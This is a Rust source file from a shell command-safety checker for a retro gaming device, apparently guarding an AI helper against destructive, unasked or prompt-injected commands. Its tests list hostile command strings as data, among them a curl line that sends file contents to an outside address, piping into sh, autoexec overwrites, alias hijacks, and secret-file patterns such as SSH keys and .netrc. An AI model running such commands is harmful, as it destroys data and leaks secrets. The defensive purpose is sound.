    let asks = |by: &str| words.split(|c: char| !c.is_alphanumeric() && c != '-').any(|w| if by.len() > 4 { w.starts_with(by) } else { w == by });
    let reader = read(line, "/", &[], &[], false)?;
    let changes = |one: &Simple| match one.name {
        "ssh" => one.words.iter().any(|w| matches!(&*w.text, "pair" | "forget" | "remove" | "on" | "off")),
        "bluetooth" | "wifi" | "allow" => one.words.first().is_some_and(|w| w.text != "list"),
        "ask" => one.words.first().is_some_and(|w| matches!(&*w.text, "setup" | "on" | "off" | "new")),
        _ => false,
    };
    reader.all.iter().filter(|one| changes(one)).find_map(|one| {
        let (name, by) = PEOPLES.iter().find(|p| p.0 == one.name)?;
        (!by.split(' ').any(asks)).then_some(*name)
    })
}

/// Whether what a line says may be somebody else's words: then whoever reads them may have been told something.
pub fn is_foreign(line: &str, folder: &str) -> bool {
    read(line, folder, &[], &[], false).is_none_or(|r| r.all.iter().any(|one| !is_in(OURS, one.name)) || !r.scripts.is_empty())
}

/// A script that only looks, or makes what wasn't there before: it may run without a person who has read it.
async fn is_harmless(ctx: &Ctx, path: &str, own: &[String], settings: &[&'static str], foreign: bool) -> bool {
    let Ok(Some(found)) = ctx.look(path).await else { return false };
    if found.is_folder() || found.entry.size > SCRIPT {
        return false;
    }
    let Ok(text) = ctx.read(path, 0, SCRIPT as usize).await else { return false };
    let text = crate::text::decode(&text);
    let Some(reader) = read(&text, &ctx.folder, own, settings, true) else { return false };
    let may = |one: &Simple| one.deed(settings) == Deed::Looks || is_in(IN_SCRIPTS, one.name);
    if reader.worst.is_some_and(|w| w > Deed::Changes) || !reader.runs.is_empty() || !reader.scripts.is_empty() || !reader.all.iter().all(may) {
        return false;
    }
    // Where that leads is only right if it goes nowhere else before.
    if reader.all.iter().any(|one| one.name == "cd") && !reader.to.is_empty() {
        return false;
    }
    // Somebody else's words may be in it: then it takes nothing out of this device.
    if foreign && (reader.all.iter().any(|one| is_lure(one, &ctx.folder)) || reader.to.iter().any(|t| leads_out(&ctx.whole(&t.0.text)))) {
        return false;
    }
    for (to, behind) in &reader.to {
        if !behind && there(ctx, to).await.is_some() {
            return false;
        }
    }
    true
}

/// Whether it takes something out of this device, or starts what nobody knows here. He may have been talked into that.
fn is_lure(one: &Simple, folder: &str) -> bool {
    !is_in(LOOKS, one.name) && !is_in(NO_FILES, one.name) && (one.words.iter().any(|w| leads_out(&path::whole(folder, &w.text))) || one.flags.iter().any(|f| f.1.contains('/')))
}

/// With what is there now. `foreign`: he has read somebody else's words on the way to this line.
pub async fn weigh(ctx: &Ctx, line: &str, foreign: bool) -> Weighed {
    let own = ctx.port.borrow().own.clone();
    let settings = ctx.now(|w| w.settings()).await;
    let mut all = Weighed { deed: Deed::Grave, losses: Vec::new(), notes: Vec::new(), leaves: false, asks_again: false, sure: Rc::new(crate::guard::Guard::after_yes(&ctx.port.borrow())) };
    let Some(reader) = read(line, &ctx.folder, &own, settings, false) else { return all };
    all.deed = reader.worst.unwrap_or(Deed::Looks);
    // What stands behind a cd means another folder than the one that is looked at here. And of very many nobody looks at the last ones.
    let goes = reader.all.iter().any(|one| one.name == "cd") && (all.deed != Deed::Looks || !reader.runs.is_empty() || !reader.scripts.is_empty());
    if goes || reader.to.len() > SOME || reader.all.len() > SOME && all.deed != Deed::Looks {
        all.deed = Deed::Grave;
    }
    all.asks_again = line.starts_with("rm ") && matches!(&reader.all[..], [one] if one.name == "rm" && !one.has('i'));
    all.leaves = !reader.runs.is_empty() || reader.all.iter().any(|one| matches!(one.name, "run" | "go"));
    for name in &reader.runs {
        let found = crate::commands::runs(ctx, name).await.map(|f| f.path).unwrap_or_default();
        // An app of this device, by its name alone.
        let is_app = path::inside(&found, "/apps").is_some() && found.to_ascii_lowercase().ends_with(".app");
        all.deed = all.deed.max(if is_game(&found) || is_app && !foreign { Deed::Changes } else { Deed::Grave });
    }
    for name in &reader.typed {
        // `dir` is ls only as long as nobody has written a dir.sh.
        if is_own(ctx, name).await {
            all.deed = Deed::Grave;
            all.notes.push(format!("{name} is a script or a program of yours here."));
        }
    }
    for path in &reader.scripts {
        // It may be somewhere else: then it is looked for.
        if !is_harmless(ctx, path, &own, settings, foreign).await {
            all.deed = Deed::Grave;
            all.losses.push("In a script nobody is asked before something is replaced or removed.".into());
        }
    }
    all.leaves &= reader.scripts.is_empty();
    if foreign && (reader.all.iter().any(|one| is_lure(one, &ctx.folder)) || reader.to.iter().any(|t| leads_out(&ctx.whole(&t.0.text)))) {
        all.deed = Deed::Grave;
        all.notes.push("He has read something that isn't yours before this, and it takes something out of this device.".into());
    }
    for name in reader.sets.iter().take(SOME) {
        let until = ctx.port.borrow().now + 1_000_000;
        if let Ok(seen) = Box::pin(crate::script::seen(ctx, &format!("set {name}"), settings, 200, until)).await {
            let old = seen.said.trim().lines().next().unwrap_or_default().split_whitespace().collect::<Vec<_>>().join(" ");
            all.notes.extend((!old.is_empty()).then(|| format!("Until now: {old}")));
        }
    }
    for (to, behind) in reader.to.iter().filter(|t| !is_open(&t.0)).take(SOME) {
        if !behind && let Some(name) = there(ctx, to).await {
            all.losses.push(format!("{name} is there already: what is in it is gone then."));
        }
    }
    let changing = reader.all.iter().filter(|one| !is_in(NO_FILES, one.name) && (one.name == "tee" || one.deed(settings) == Deed::Changes));
    let named = changing.flat_map(|one| one.words.iter().map(|w| (&w.text, one.name == "tee")).chain(one.flags.iter().map(|f| (&f.1, false))));
    for (path, behind) in named.chain(reader.to.iter().map(|t| (&t.0.text, t.1))).filter(|p| !p.0.is_empty() && !p.0.contains(syntax::UNKNOWN)).take(4 * SOME) {
        if let Some(why) = Box::pin(plants(ctx, path, behind)).await {
            all.deed = Deed::Grave;
            all.notes.push(why);
        }
    }
    if all.deed != Deed::Looks {
        let mut untold = Box::pin(plants_all(ctx, &reader, &all.sure)).await;
        // A folder is said with what is in it.
        let parents: Vec<String> = untold.iter().map(|p| path::parent(p).into()).collect();
        untold.retain(|p| !parents.contains(p));
        let some = untold.iter().take(SOME / 2).map(|p| path::shown(p)).collect::<Vec<_>>().join(", ");
        let more = if untold.len() > SOME / 2 { format!(" and {} more", untold.len() - SOME / 2) } else { String::new() };
        all.losses.extend((!untold.is_empty()).then(|| format!("It brings {some}{more}. Flyback starts that by itself or goes by it, or the name means something else until now.")));
    }
    for one in reader.all.iter().take(SOME) {
        loses(ctx, one, &mut all).await;
    }
    if all.deed != Deed::Looks && let Some(name) = Box::pin(finds_key(ctx, &reader)).await {
        all.losses.push(format!("There are keys or passwords in it ({name}). In a file with another name Stan can read them."));
    }
    if reader.all.iter().any(|one| one.name == "press" && one.has('t')) && ctx.port.borrow().private {
        // On a page of the menu that only chooses an entry. But another command of the line may leave the page.
        let is_chosen = reader.all.len() == 1 && ctx.now(|w| w.door().steer.menu).await;
        all.losses.extend((!is_chosen).then(|| "He has read something of yours before this, and now he types into a program. That may send it out.".into()));
    }
    if !all.losses.is_empty() {
        all.deed = Deed::Grave;
    }
    if let Some(word) = blank(line) {
        all.notes.push(format!("{word} stands for a name that only you know: put it there."));
    }
    all
}

/// A file that says by its name that a key is in it, among those of which the line takes what is in them.
async fn finds_key(ctx: &Ctx, reader: &Reader<'_>) -> Option<String> {
    let until = ctx.port.borrow().now + DEEP_US;
    let mut all: Vec<(&Word, &str, bool)> = reader.from.iter().map(|w| (w, &*ctx.folder, false)).collect();
    let here = Word { text: ".".into(), quoted: true };
    for one in reader.all.iter().filter(|one| !is_in(NO_TEXT, one.name)) {
        let is_deep = match one.name {
            "tar" => true,
            "hdimage" => true,
            "zip" | "grep" | "diff" => one.has('r') || one.has('R'),
            "find" => one.words.iter().any(|w| w.text.starts_with("-exec") || w.text == "-ok"),
            "history" => return Some("~/.history".into()),
            _ => false,
        };
        let folder = one.flags.iter().rfind(|f| one.name == "tar" && f.0 == 'C').map_or(&*ctx.folder, |f| &*f.1);
        let words = one.words.iter().filter(|w| !w.text.starts_with('-'));
        all.extend(words.clone().filter(|w| !is_open(w)).map(|w| (w, folder, is_deep)));
        if words.clone().any(is_open) {
            all.extend(reader.loops.iter().filter(|w| !is_open(w)).map(|w| (w, &*ctx.folder, is_deep)));
        }
        if one.name == "grep" && is_deep && one.words.len() < 2 {
            all.push((&here, folder, true));
        }
    }
    let mut folders = Vec::new();
    for (word, folder, is_deep) in all {
        let there = Ctx { folder: ctx.whole(folder), ..ctx.clone() };
        for f in crate::commands::one(&there, word).await.unwrap_or_default() {
            match f.is_folder() {
                false if is_private(&f.path) => return Some(path::shown(&f.path)),
                true if is_deep => folders.push((f.path, String::new())),
                _ => (),
            }
        }
    }
    let mut found = None;
    below(ctx, folders, until, &mut |path, _, is_folder| {
        found = (!is_folder && is_private(path)).then(|| path::shown(path));
        found.is_some()
    }).await;
    found
}

/// Whether the shell takes a file for this name, and not what Flyback knows by it.
async fn is_own(ctx: &Ctx, name: &str) -> bool {
    let is_ours = table::resolve(&mut Vec::from([Word { text: name.into(), quoted: false }]), false).is_some();
    if is_ours || name.contains('/') || matches!(name, "" | "." | "..") {
        return false;
    }
    for folder in [places::BIN, places::OLD_BIN, "/apps", &ctx.folder] {
        for name in [String::from(name), format!("{name}.sh")] {
            if matches!(ctx.look(&path::join(folder, &name)).await, Ok(Some(found)) if !found.is_folder()) {
                return true;
            }
        }
    }
    false
}

/// A file that is there, as people call it.
async fn there(ctx: &Ctx, word: &Word) -> Option<String> {
    is_there(ctx, &word.text).await
}

pub async fn is_there(ctx: &Ctx, path: &str) -> Option<String> {
    let found = ctx.look(&ctx.whole(path)).await.ok()??;
    let is_file = matches!(found.entry.kind, Kind::File | Kind::Game) && !found.path.starts_with("/dev/");
    is_file.then(|| path::shown(&found.path))
}

/// `part copy` into a file: nothing on a disk changes, but all that is on it comes where he can read it.
async fn copies_disk(ctx: &Ctx, one: &Simple) -> bool {
    let (Some(verb), Some(to)) = (one.words.first(), one.words.get(2)) else { return false };
    one.name == "part" && path::same(&verb.text, "copy") && !is_open(to) && !crate::part::place::Place::is_disk(ctx, &to.text).await
}

async fn loses(ctx: &Ctx, one: &Simple, all: &mut Weighed) {
    if copies_disk(ctx, one).await {
        all.losses.push("All that is on that disk is in this file then, also keys and passwords: Stan can read them there.".into());
        return;
    }
    // Else some of them would be there already when it comes to this one.
    if let ("mv", [from @ .., _]) = (one.name, &one.words[..]) {
        for word in from.iter().filter(|w| !is_open(w)) {
            let kept = crate::commands::one(ctx, word).await.unwrap_or_default().into_iter().find(|f| is_kept(&f.path) || crate::errand::leads(&f.path));
            all.losses.extend(kept.map(|f| format!("Flyback keeps {} or starts it by itself: it isn't there any more then.", path::shown(&f.path))));
        }
    }
    let text = |i: usize| one.words.get(i).map_or("", |w| w.text.as_str());
    let loss = match (one.name, text(0)) {
        ("rm" | "rmdir", _) => {
            for word in one.words.iter().filter(|w| !is_open(w)).take(SOME) {
                if !word.quoted && path::is_pattern(&word.text) {
                    all.losses.push(format!("All that fits {} is gone then, and nobody brings it back.", word.text));
                } else if let Ok(Some(found)) = ctx.look(&ctx.whole(&word.text)).await {
                    let more = if found.is_folder() { " and all that is in it" } else { "" };
                    all.losses.push(format!("{}{more} is gone then, and nobody brings it back.", path::shown(&found.path)));
                }
            }
            ""
        }
        ("mv", _) if one.words.last().is_some_and(|w| path::inside(&ctx.whole(&w.text), "/tmp").is_some()) => "What is in /tmp is gone when the power goes off.",
        ("format", disk) if !disk.is_empty() => "All that is on that disk is gone then, and nobody brings it back.",
        ("floppy", verb) if ["write", "erase"].iter().any(|v| path::same(v, verb)) => "All that is on the disk in the drive is gone then, and nobody brings it back.",
        ("part", verb) if !matches!(verb, "" | "list" | "show" | "check" | "screen") => "What is on a disk may be gone then, and nobody brings it back. It asks once more before.",
        ("ask", "new") => "The talk until now is gone then.",
        ("history", _) if one.has('c') => "All lines from before are gone then.",
        ("reset", _) if one.has('n') => "What the game has written on its disk is gone then.",
        ("kill", _) => "It ends without a state: what was played since the last one is gone then.",
        ("button", "reset") => "Your own buttons for this game are gone then.",
        ("wifi" | "ssh" | "dial" | "bluetooth", "remove" | "forget") => "It is forgotten then, and has to be set up anew.",
        ("ip", "set" | "dhcp") => "The address changes: whoever is connected now is cut off.",
        ("find", _) if one.words.iter().any(|w| w.text == "-delete") => "All that it finds is gone then, and nobody brings it back.",
        ("patch" | "split" | "dd", _) => "It writes over files that are there, without asking.",
        ("tar" | "gunzip" | "gzip" | "unzip" | "cp" | "mv", _) if one.is_rash() => "It replaces files that are there, without asking.",
        _ => "",
    };
    all.losses.extend((!loss.is_empty()).then(|| loss.into()));
    let named = |w: &String| Word { text: w.clone(), quoted: true };
    let written: Vec<Word> = match one.name {
        "tee" if !one.has('a') => one.words.clone(),
        "sed" if one.has('i') => one.words.iter().skip(1).cloned().collect(),
        "sort" => one.flags.iter().filter(|f| f.0 == 'o').map(|f| named(&f.1)).collect(),
        _ => Vec::new(),
    };
    for word in written.iter().take(SOME) {
        if let Some(name) = there(ctx, word).await {
            all.losses.push(format!("{name} is written anew: what is in it now is gone then."));
        }
    }
    if matches!(one.name, "geometry" | "shape") {
        let words: Vec<&str> = one.words.iter().map(|w| w.text.as_str()).collect();
        all.notes.extend(crate::menus::before(ctx, one.name == "shape", &words).await);
    }
}

/// `mkdir` of folders that are all there: nothing is left to be done.
pub async fn is_made(ctx: &Ctx, line: &str) -> bool {
    let Some(reader) = read(line, &ctx.folder, &[], &[], false).filter(|r| r.to.is_empty()) else { return false };
    let [one] = &reader.all[..] else { return false };
    if one.name != "mkdir" || one.words.is_empty() || one.words.len() > SOME {
        return false;
    }
    for word in &one.words {
        if is_open(word) || !matches!(ctx.look(&ctx.whole(&word.text)).await, Ok(Some(found)) if found.is_folder()) {
            return false;
        }
    }
    true
}

/// What can't work, as what it is for isn't here: with the nearest names, for whoever has thought of the line. Only of its first command, as that may bring what the
/// others want.
pub async fn misses(ctx: &Ctx, line: &str) -> Result<(), String> {
    if blank(line).is_some() {
        return Ok(());
    }
    let own = ctx.port.borrow().own.clone();
    let settings = ctx.now(|w| w.settings()).await;
    let Some(reader) = read(line, &ctx.folder, &own, settings, false) else { return Ok(()) };
    let Some(one) = reader.all.first() else { return Ok(()) };
    let from = match one.name {
        "run" if one.flags.is_empty() && !one.words.is_empty() && !one.words.iter().any(is_open) => {
            // An app may have words behind its name, and a game a name without quotes.
            let name = one.name_of_all();
            for name in [&name, &one.words[0].text] {
                if crate::commands::runs(ctx, name).await.is_ok() {
                    return Ok(());
                }
            }
            return Err(nothing(ctx, &name).await);
        }
        // By its name alone it may be one of the person's own commands.
        "sh" | "." if one.words.first().is_some_and(|w| !w.text.contains('/') && !matches!(&*w.text, "." | "..")) && matches!(ctx.look(&path::join(places::BIN, &one.words[0].text)).await, Ok(Some(_))) => return Ok(()),
        "sh" | "." if one.flags.is_empty() => &one.words[..one.words.len().min(1)],
        // The last one is where it goes.
        "cp" | "mv" => &one.words[..one.words.len().saturating_sub(1)],
        "ls" | "cat" | "rm" | "cd" | "du" | "tree" | "less" | "stat" | "head" | "tail" | "unzip" | "file" => &one.words[..],
        _ => return Ok(()),
    };
    for word in from.iter().filter(|w| !is_open(w) && w.text != "-").take(SOME) {
        let whole = ctx.whole(&word.text);
        let (folder, name) = (path::parent(&whole), path::name(&whole));
        if path::is_pattern(folder) && !word.quoted {
            // Only the run finds out.
            continue;
        }
        if !word.quoted && path::is_pattern(name) {
            let Ok(all) = ctx.list(folder).await else { return Err(format!("there is no folder {folder}")) };
            if !all.iter().any(|e| path::fits(name, &e.name)) {
                return Err(format!("nothing in {folder} fits {name}"));
            }
        } else {
            match ctx.look(&whole).await {
                Ok(None) => return Err(nothing(ctx, &word.text).await),
                Ok(Some(found)) if one.name == "cd" && !found.is_folder() => return Err(format!("{whole} is no folder")),
                _ => (),
            }
        }
    }
    Ok(())
}

/// Of a name that isn't there.
async fn nothing(ctx: &Ctx, name: &str) -> String {
    let near = crate::commands::nearest(ctx, path::name(name)).await;
    let all: Vec<String> = near.iter().map(|p| crate::parse::quote(p, false)).collect();
    if all.is_empty() { format!("there is no {name}, and nothing that is called like it") } else { format!("there is no {name}. What is there and is called like it: {}", all.join(", ")) }
}

#[cfg(test)]
mod tests {
    use super::*;

    const SETTINGS: [&str; 3] = ["volume", "tick", "wifi"];

    #[test]
    fn who_only_looks() {
        for line in [
            "ls", "ls -l /net/nas", "dir", "cat /home/a | grep -i x | wc -l", "find / -name '*.smc'", "find /net/nas -size +1M | head", "find . -name '*.txt' -exec wc -l {} \\;", "find . -exec ls {} +", "df", "tail -n 3 a", "sort -r a", "tar -tf a.tgz", "tar tf a.tgz", "unzip -l a.zip", "volume", "set volume", "set", "geometry",
            "geometry x", "mode", "ls 2>/dev/null", "for f in /games/*; do echo \"$f\"; done", "x=$(ls); echo $x", "cd /games && ls", "[ -e a ] && echo yes", "ls > /dev/null", "save", "option", "button", "button a", "help cp", "ps", "wifi", "wifi list", "bluetooth list", "ls | sort -k size --reverse", "ls | head -n 3", "jobs",
            "sed 's/a/b/' a", "sed -n '2,5p' a", "sed -E 's/(a)/\\1/g' \"$f\"", "ls | sed s/a/b/ | wc -l", "awk '{ print $1 }' a", "awk -F: '$2 > 5 { n++ } END { print n }' a", "find . -name *.txt", "find . -name \"*.$x\"", "FILE=a; cat $FILE", "for I in 1 2; do echo $I; done", "printf -v x y", "echo $((x = 5))",
            "floppy", "floppy info -d b", "floppy rpm", "floppy set", "part", "lsblk", "part show 1:2", "part check /usb/STICK",
        ] {
            assert_eq!(of(line, "/home", &[], &SETTINGS), Deed::Looks, "{line}");
        }
    }

    #[test]
    fn who_changes_something() {
        for line in [
            "cp a b", "cp -r /usb/STICK/music /", "mkdir x", "mv a b", "echo a > /home/new.txt", "ls >> list", "volume 40", "volume = 40", "set tick off", "geometry width 1", "columns 40", "touch a", "zip a.zip b", "unzip a.zip", "tar -cf a.tar b", "tar -xf a.tar", "eject STICK",
            "for f in /net/nas/*.smc; do cp \"$f\" /games/snes; done", "overlay", "run /games/c64/a.d64", "/games/c64/a.d64", "ls | tee -a log", "mode 288p50", "button a fire", "button -r 3 a fire", "mode -s 288p50", "disk 2", "disk -d 2 1", "disk -d 2 -e", "mkdisk -n A a.adf", "mkdisk -s 20M a.hdf", "ls | sort -k size > list",
            "sort -o a b", "sort --output=a b", "cp a $HOME/new", "cp a \"$HOME/new\"", "mkdir \"disk$i\"", "mkdir disk$i", "mkdir new/$(date +%Y)", "cp a.txt a-$(date +%Y).txt", "mv \"$f\" \"new/$f\"", "touch \"/home/new/$x\"", "tar -cf new.tar *.txt", "sed 's/a/b/' a > b",
            "floppy read a.adf", "floppy read -d b -r 3 a.scp", "floppy convert a.scp a.adf",
        ] {
            assert_eq!(of(line, "/home", &[], &SETTINGS), Deed::Changes, "{line}");
        }
    }

    /// Delete, overwrite, format, whatever goes out into the network, and whatever nobody can look into.
    #[test]
    fn entries_are_no_files() {
        for line in ["press -t system", "press system", "menu system", "press -t net"] {
            assert_eq!(of(line, "/", &[], &[]), Deed::Changes, "{line}");
        }
        assert_eq!(of("mkdir system", "/", &[], &[]), Deed::Grave);
    }

    #[test]
    fn what_he_does_only_if_asked_to() {
        for (line, words, is) in [
            ("ssh pair", "start the machine and press fire", Some("ssh")), ("ssh pair", "let my Mac in", None), ("ssh pair", "kopple meinen Rechner", None), ("df; bluetooth pair", "drück start", Some("bluetooth")),
            ("bluetooth", "drück start", None), ("bluetooth list", "drück start", None), ("bluetooth pair", "verbinde den neuen Controller", None), ("allow set weather internet yes", "how is the weather", Some("allow")), ("ask setup key", "was ist auf dem Bildschirm", Some("ask")),
            ("ask new", "das hat Bestand", Some("ask")), ("wifi off", "das WLAN soll aus", None), ("ssh somebody@attic", "look there", None), ("rm x", "", None),
        ] {
            assert_eq!(is_unasked(line, words), is, "{line}: {words}");
        }
    }

    #[test]
    fn what_needs_a_yes_each_time() {
        for line in [
            "rm a", "del a", "ls; rm a", "echo $(rm a)", "echo \"${x:-$(rm a)}\"", "if true; then rm a; fi", "format", "format 1", "part screen", "part remove 1:1", "part show $x; part grow 1:1", "part $x 1:1", "part backup 1 /tmp/a.img", "part -f show 1", "cp -f a b", "find . -delete", "find . -name x -exec rm {} \\;", "find . -exec wc {} \\; -exec rm {} \\;", "find . -exec cat {} \\;", "find . -exec $x {} \\;", "find . -execdir wc {} +", "find . -exec wc {} \\; -delete", "find . -ok rm {} \\;", "ls | xargs rm", "awk 'BEGIN { system(\"rm a\") }'", "sed -i s/a/b/ x", "sed 's/a/b/w x' y",
            "curl http://198.51.100.7/$(cat a)", "wget x", "scp a b:", "ssh a b", "ftp a", "nc a 1", "dig a", "ping a", "telnet a", "run x.sh", "sh x.sh", ". x.sh", "./x.sh", "/apps/a.app", "ringlet", "run ringlet", "eval ls", "$x", "$(echo rm) a", "f() { rm a; }", "alias ls=rm", "trap 'rm a' EXIT",
            "PATH=/tmp", "PATH=/tmp ls", "echo a > \"$x\"", "echo rm > /home/autoexec.sh", "echo rm >> /home/autoexec.sh", "cp a /home/bin/ls", "cp a /apps", "mv /home/autoexec.sh a", "cp a /config.txt", "cp a /system/stan", "ls | tee a", "button reset", "kill 1", "reboot", "poweroff", "history -c",
            "ask new", "allow set x files yes", "format -t exfat -n A 1", "home set /usb/A", "home set card", "reset", "reset -n", "ssh forget a", "tftp get a b", "mkdisk -f -n A a.adf", "mkdisk --force -n A a.adf", "rm --recursive a", "sort -o /home/bin/a b", "for PATH in a; do ls; done", "for IFS in a; do ls; done", "((PATH=5))", "echo $((IFS=5))", "echo ${PATH:=x}", "echo ${HOME=x}", "printf -v PATH x", "printf -v $x y", "HOME=/tmp", "sed 'w x' a", "sed -n '1w x' a", "sed $x a", "sed s/a*/b/ a", "sed -f x a", "sed s/a/b/ $x", "awk '{ print > \"x\" }' a", "awk '{ print | \"sh\" }' a", "awk 'BEGIN { \"rm a\" | getline }'", "awk -f x a", "awk \"$x\" a", "awk '{ print }' $x", "wifi remove a", "bluetooth remove 1", "growfs", "dial remove a", "wifi off", "set wifi off", "wifi = off", "tail -f a", "tar -xUf a", "history", "grow", "ip set 10.0.0.1/24", "load 1", "nonsense", "ls 'a", "dd if=a of=b", "ll", "cat a &> /home/bin/x",
            "floppy write a.adf", "floppy write -d b a.adf", "floppy erase", "gw erase", "floppy WRITE a.adf", "floppy -d b erase", "floppy read -f a.adf", "floppy convert -f a.scp b.adf", "floppy set a 5.25dd", "floppy clean", "floppy seek 3", "floppy $x a.adf", "floppy read /home/autoexec.sh",
        ] {
            assert_eq!(of(line, "/home", &["ll".into()], &SETTINGS), Deed::Grave, "{line}");
        }
        assert_eq!(of("cp /games/a b.sh", "/home/bin", &[], &SETTINGS), Deed::Grave, "where one stands counts, too");
    }

    /// An option is one however it is written, and what only the run knows is never harmless where it says what to do, or where to.
    #[test]
    fn hidden_words() {
        for line in [
            "sort -o\"/home/autoexec.sh\"", "sort -'o' /home/bin/a b", "'sort' -o'/apps/a' b", "x=-o/home/a; sort $x f", "sort $(echo -o f) g", "sort f ''$x", "sort \"\"-o /home/bin/a b", "x=-delete; find . $x", "find . \"-delete\"", "find *", "tail $x", "x=x; tar t$x a.tar", "tar $x a.tar", "tar -t$x -f a.tar", "unzip -l $x", "unzip $x a.zip",
            "cp $x a b", "cp -$x a b", "x=/tmp; mv dir $x", "cp a \"$x\"", "cp a $(echo /home/bin)", "cp a /home/b*n", "cp /home/b*/a b", "mkdir $x", "touch \"$x\"", "for f in a; do mkdir \"$f\"; done", "gzip $x", "tee -a $x < a", "mkdir -$x", "mkdir \"/home/bin/$x\"", "cp a \"/home/b*n/$x\"", "cp a $HOME/bin", "cp a \"$HOME/autoexec.sh\"", "find . -name *", "find . *[.e]", "find . \"$x\"", "tar -tf a.tar *", "sort -o $x a", "sort -o a $x", "sort -o /home/a* b", "cp $f new", "tar -xf \"$x\"", "tar -cf $x a", "zip $x a", "zip a.zip $x",
            "x='volume 30'; set $x", "set $(echo volume 30)", "set *", "button $x", "option $(echo a 1)", "geometry $x", "shape $x", "mode $x", "check $x", "set wifi $x",
            "cp /home/box/autoexec.sh /home", "cp box/autoexec.sh .", "cp -r box/bin /home", "cp -r box/* /home", "cp box/a* /home", "cp \"$f\" /home", "cp x/config.txt /", "cp x/tryboot.txt /", "mv x/autoexec.sh .", "cp a /roms/b", "cp -r /home /usb/A", "cp -r /home/* /usb/A/home", "cp a /card/home/autoexec.sh", "cp x/autoexec.sh /HOME/", "echo a | tee /home/b*n/x",
        ] {
            assert!(!matches!(of(line, "/home", &[], &["volume"]), Deed::Looks | Deed::Changes), "{line}");
        }
        for (line, is) in [
            ("sort \"-o\" a", Deed::Looks), ("sort \"a b\" '*'", Deed::Looks), ("ls $x", Deed::Looks), ("cat \"$f\"", Deed::Looks), ("for f in *.txt; do sort \"$f\"; done", Deed::Looks), ("echo *", Deed::Looks), ("head -n 1 $x", Deed::Looks), ("find . -name \"*.$x\"", Deed::Looks), ("set volume $x", Deed::Changes), ("volume $x", Deed::Changes), ("cp *.txt /home/b", Deed::Changes), ("cp box/* /tmp", Deed::Changes),
            ("cp \"$f\" /home/b", Deed::Changes), ("mv \"$f\" /games/snes", Deed::Changes), ("zip a.zip *.txt", Deed::Changes), ("tar -cf a.tar \"$x\"", Deed::Changes), ("for f in a b; do mkdir -p /home/c; done", Deed::Changes), ("sleep $x", Deed::Changes), ("mkdir 'a b'", Deed::Changes),
        ] {
            assert_eq!(of(line, "/home", &[], &["volume"]), is, "{line}");
        }
        for (path, is) in [("/net/nas/a", true), ("/n*/nas", true), ("/home/../usb/A", true), ("/usb", true), ("/home/*", false), ("/NET/nas", true), ("/games/a", false)] {
            assert_eq!(leads_out(&path::whole("/", path)), is, "{path}");
        }
    }

    /// Names under which the shell would take a file for something else.
    #[test]
    fn names_that_are_taken() {
        for name in ["dir", "ll", "info", "copy", "play", "c64", "games", "Music"] {
            assert!(is_taken(name), "{name}");
        }
        // These go before any file, or mean nothing yet.
        for name in ["ls", "test", "backup", "volume", "hello"] {
            assert!(!is_taken(name), "{name}");
        }
        for (path, is) in [("/home/dir.sh", Some(("dir", true))), ("/home/LL.SH", Some(("LL", true))), ("/home/ll", Some(("ll", false))), ("/home/dir.txt", None), ("/home/.sh", None), ("/home/..sh", None), ("/home/...sh", None)] {
            assert_eq!(starts_as(path), is, "{path}");
        }
        for path in ["/home/sources.txt", "/HOME/dial.txt", "/home/.history", "/home/.gemini/x", "/card/home/irc.txt"] {
            assert!(is_list(path), "{path}");
        }
    }

    #[test]
    fn what_nobody_shows() {
        for path in ["/home/box.key", "/system/stan", "/usb/A/system/ssh/login", "/home/Passwords.txt", "/home/id_ed25519", "/net/nas/api-token", "/SYSTEM/WIFI", "/card/system/stan", "/home/.netrc"] {
            assert!(is_secret(path), "{path}");
        }
        for path in ["/home/a.txt", "/games/keyboard.d64", "/home/keys.txt", "/music/monkey.mod"] {
            assert!(!is_secret(path), "{path}");
        }
    }
}
